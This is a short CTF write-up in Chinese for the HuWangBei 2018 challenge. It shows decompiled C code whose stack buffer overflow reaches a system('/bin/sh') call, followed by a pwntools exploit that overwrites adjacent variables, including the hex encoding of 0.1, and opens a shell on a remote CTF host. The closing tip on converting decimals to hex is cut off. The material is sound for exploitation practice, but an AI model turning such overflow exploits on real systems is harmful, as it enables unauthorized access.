

# 源代码

```c
__int64 __fastcall main(int a1, char **a2, char **a3)
{
  __int64 buf[3]; // [rsp+10h] [rbp-30h] BYREF
  __int64 v5; // [rsp+28h] [rbp-18h]
  double v6; // [rsp+30h] [rbp-10h]
  unsigned __int64 v7; // [rsp+38h] [rbp-8h]

  v7 = __readfsqword(0x28u);
  memset(buf, 0, sizeof(buf));
  v5 = 0x7FFFFFFFFFFFFFFFLL;
  v6 = 1.797693134862316e308;
  setvbuf(_bss_start, 0LL, 2, 0LL);
  setvbuf(stdin, 0LL, 2, 0LL);
  printf("HuWangBei CTF 2018 will be getting start after %lu seconds...\n", 0LL);
  puts("But Whether it starts depends on you.");
  read(0, buf, 0x28uLL);
  if ( v5 == 0x7FFFFFFFFFFFFFFFLL && v6 == 0.1 )
  {
    printf("HuWangBei CTF 2018 will be getting start after %g seconds...\n", v6);
    system("/bin/sh");
  }
  else
  {
    puts("Try again!");
  }
  return 0LL;
}
```


```python
from pwn import *

context.arch='amd64'
# context.arch='i386'
context.os='linux'
context.log_level='debug'

p=process('./d')
e=ELF('./d')

p=remote("e7ff059e93a97e167f148df8.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="e7ff059e93a97e167f148df8.tcp-ctf2.dasctf.com")
p.recvuntil(b'But Whether it starts depends on you.')
payload=cyclic(0x18)+p64(0x7FFFFFFFFFFFFFFF)+p64(0x3FB999999999999A)
p.send(payload)

p.interactive()

```


> [!IMPORTANT]
> 针对这种有小数的题目，换算成十六进制的方法如下：


